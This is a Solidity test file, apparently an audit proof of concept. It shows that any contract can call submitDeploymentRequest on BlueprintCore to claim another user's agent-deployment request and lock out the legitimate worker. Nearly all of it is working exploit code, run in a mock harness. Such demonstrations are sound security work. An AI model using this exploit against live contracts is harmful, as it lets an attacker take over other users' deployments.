// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../src/BlueprintCore.sol";

contract WorkerClaimer_213_L15b1_r2 {
    function claim(address blueprint, bytes32 projectId, bytes32 requestID) external {
        (bool ok,) = blueprint.call(
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId, requestID)
        );
        require(ok, "claim failed");
    }
}

contract Exploit_213_L15b1_r2 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    WorkerClaimer_213_L15b1_r2 internal claimer;

    function exploit() internal override {
        claimer = new WorkerClaimer_213_L15b1_r2();

        _victim(USER);
        _attacker(address(claimer));
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _setupPayment();

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        bytes32 requestA = _createAgent(projectA, "proposalA");
        bytes32 requestB = _createAgent(projectB, "proposalB");

        bytes memory claimA =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, requestA);
        vm.prank(workerAddress);
        bool okBefore = _probe("legitWorkerClaims", address(blueprint), claimA);
        assertTrue(okBefore, "legitimate claim before attack failed");

        claimer.claim(address(blueprint), projectB, requestB);

        (BlueprintCore.Status status, address deployWorker) = blueprint.requestDeploymentStatus(requestB);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "attacker did not claim request");
        assertEq(deployWorker, address(claimer), "attacker not bound as worker");

        bytes memory claimB =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, requestB);
        vm.prank(workerAddress);
        bool okAfter = _probe("legitWorkerClaims", address(blueprint), claimB);
        assertFalse(okAfter, "legitimate worker could still claim after attacker");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(USER, 200e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(bytes32 projectId, string memory proposal) private returns (bytes32 requestID) {
        vm.prank(USER);
        requestID = blueprint.createAgentWithToken(
            projectId, proposal, dummyAddress, "https://server.example", address(mockToken)
        );
    }
}
